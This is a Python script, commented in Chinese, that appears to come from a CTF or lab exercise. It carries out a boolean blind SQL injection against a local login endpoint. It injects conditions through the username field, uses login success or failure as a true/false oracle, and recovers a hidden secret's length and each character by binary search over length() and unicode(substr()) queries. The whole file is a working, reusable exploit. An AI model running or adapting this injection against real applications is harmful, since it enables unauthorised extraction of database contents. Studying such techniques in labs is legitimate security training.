#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
blind.py —— 布尔盲注利用脚本（纯标准库）
==========================================================
场景：/blind 接口把 SQL 报错吞了，登录成功/失败的响应高度相似，
      页面没有任何位置回显数据。万能密码即使能登录，也拿不到 flag
      —— 因为 flag 根本不在响应里，它藏在 secret 表中。

思路：构造 username = admin' AND (条件) -- 
      条件为真 -> 查到 admin -> "Login successful"
      条件为假 -> 查不到   -> "Login failed"
      于是「登录成功与否」变成一个布尔 oracle。

流程：
  STEP B0  确认 oracle：恒真/恒假两种注入，看响应是否稳定区分
  STEP B1  盲注猜测 secret 的长度（二分，用 length()>n）
  STEP B2  逐字符二分：用 unicode(substr(secret,n,1))>mid 定位字符
  STEP B3  打印恢复出的完整 secret 与总请求数

全程不预设 flag 内容，每个字符都是从服务器一位位读出来的。
用法： python3 blind.py [http://127.0.0.1:8765]
"""

import sys
import urllib.error
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8765"
SEP = "=" * 64
COUNT = 0          # 统计总请求数，盲注的成本要可量化
SUCCESS = "Login successful"


# ---------------------------------------------------------------------------
# 基础工具：向 /blind 提交一组账号密码，返回响应体文本
# ---------------------------------------------------------------------------
def post_blind(user, pwd="x"):
    global COUNT
    COUNT += 1
    body = urllib.parse.urlencode({"username": user, "password": pwd}).encode("utf-8")
    req = urllib.request.Request(BASE + "/blind", data=body, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "ignore")


# ---------------------------------------------------------------------------
# 核心 oracle：把一个 SQL 布尔条件塞进 username，返回条件真假
# 用 -- 注释掉后面的密码校验，用 admin' AND 保证只有当条件成立时才查到记录
# ---------------------------------------------------------------------------
def oracle(condition):
    payload = "admin' AND (%s) -- " % condition
    resp = post_blind(payload)
    return SUCCESS in resp


# ---------------------------------------------------------------------------
# STEP B0 确认 oracle：先证明真假两种条件能稳定映射到两种响应
# ---------------------------------------------------------------------------
def step_b0():
    print("\n" + SEP)
    print("STEP B0  确认布尔 oracle")
    print(SEP)
    t = post_blind("admin' AND (1=1) -- ")
    f = post_blind("admin' AND (1=2) -- ")
    e = post_blind("'")                      # 单引号：报错被吞，应返回失败
    print("  恒真条件   -> %s" % t.strip())
    print("  恒假条件   -> %s" % f.strip())
    print("  单独单引号 -> %s   (报错被吞，无 SQL ERROR)" % e.strip())
    ok = (SUCCESS in t) and (SUCCESS not in f) and (SUCCESS not in e)
    print("  [+] oracle 可用" if ok else "  [-] oracle 不成立")
    return ok


# ---------------------------------------------------------------------------
# 通用二分：pred(mid) 为 True 表示目标值 > mid
# 用它统一处理长度和字符的猜测，避免重复代码
# ---------------------------------------------------------------------------
def binary_search(pred, lo, hi):
    while lo < hi:
        mid = (lo + hi) // 2
        if pred(mid):
            lo = mid + 1
        else:
            hi = mid
    return lo


# ---------------------------------------------------------------------------
# STEP B1 猜 secret 长度：length((SELECT value FROM secret))>n
# ---------------------------------------------------------------------------
def step_b1_length():
    print("\n" + SEP)
    print("STEP B1  盲注猜测 secret 长度")
    print(SEP)
    n = binary_search(lambda mid: oracle("length((SELECT value FROM secret))>%d" % mid), 0, 200)
    print("  [+] secret 长度 = %d" % n)
    return n


# ---------------------------------------------------------------------------
# STEP B2 逐字符二分：unicode(substr(...,pos,1))>mid
# 用 unicode() 拿到字符码点，ASCII/UTF-8 都可定位
# ---------------------------------------------------------------------------
def step_b2_chars(length):
    print("\n" + SEP)
    print("STEP B2  逐字符二分恢复 secret")
    print(SEP)
    out = []
    for pos in range(1, length + 1):
        code = binary_search(
            lambda mid: oracle("unicode(substr((SELECT value FROM secret),%d,1))>%d" % (pos, mid)),
            0, 127,
        )
        out.append(chr(code))
        print("  [%2d/%d] %s" % (pos, length, "".join(out)), flush=True)
    return "".join(out)


# ---------------------------------------------------------------------------
# 主流程
# ---------------------------------------------------------------------------
if __name__ == "__main__":
    print(SEP)
    print("布尔盲注  target=%s/blind" % BASE)
    print(SEP)
    if step_b0():
        n = step_b1_length()
        secret = step_b2_chars(n)
        print("\n" + SEP)
        print("[SECRET] " + secret)
        print("[总请求数] %d" % COUNT)
        print(SEP)
